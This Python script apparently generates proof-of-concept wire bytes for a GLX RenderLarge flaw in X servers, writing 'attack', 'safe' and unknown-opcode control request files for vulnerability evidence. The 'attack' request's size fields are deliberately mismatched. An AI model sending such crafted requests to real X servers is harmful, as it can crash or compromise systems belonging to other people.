#!/usr/bin/env python3
"""Emit GLX RenderLarge first-request wire bytes in the upstream pyxtest format.

Layout copied from test/pyxtest/proto/glx.py at fix commit 2abe4632:
  CARD8 reqType, CARD8 glxCode(2), CARD16 length (4-byte words),
  CARD32 contextTag, CARD16 requestNumber, CARD16 requestTotal,
  CARD32 dataBytes, then data padded to 4 bytes.
The first request's data begins with the GL command header
  CARD32 cmdlen, CARD32 opcode (1 = glCallList, pinned size entry {8, ~0}).
"""
import struct
import sys
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "evidence"
OUT.mkdir(exist_ok=True)
GLX_MAJOR = 131
CONTEXT_TAG = 0x54414f55   # TAOU chosen tag, not used by pinned sink


def render_large(data_bytes: int, cmdlen: int = 12, opcode: int = 1):
    gl_header = struct.pack("<II", cmdlen, opcode)
    payload = gl_header + b"\x44" * (data_bytes - len(gl_header))
    assert len(payload) == data_bytes and data_bytes >= 8
    length = (16 + len(payload)) // 4
    wire = struct.pack("<BBHIHHI", GLX_MAJOR, 2, length, CONTEXT_TAG, 1, 2,
                       data_bytes) + payload
    assert len(wire) == 16 + data_bytes and wire[10:12] == struct.pack("<H", 2)
    return wire


for name, n in (("attack", 4096), ("safe", 12)):
    path = OUT / f"wire-{name}.bin"
    path.write_bytes(render_large(n))
    print(f"{path} {path.stat().st_size} bytes dataBytes={n} cmdlen=12")

# Unknown-opcode control: fixed and vulnerable pins both reject before memcpy.
path = OUT / "wire-badopcode.bin"
gl_header = struct.pack("<II", 12, 999)
payload = gl_header + b"\x44" * (4096 - len(gl_header))
path.write_bytes(struct.pack("<BBHIHHI", GLX_MAJOR, 2, (16 + 4096) // 4,
                             CONTEXT_TAG, 1, 2, 4096) + payload)
print(f"{path} {path.stat().st_size} bytes dataBytes=4096 opcode=999")
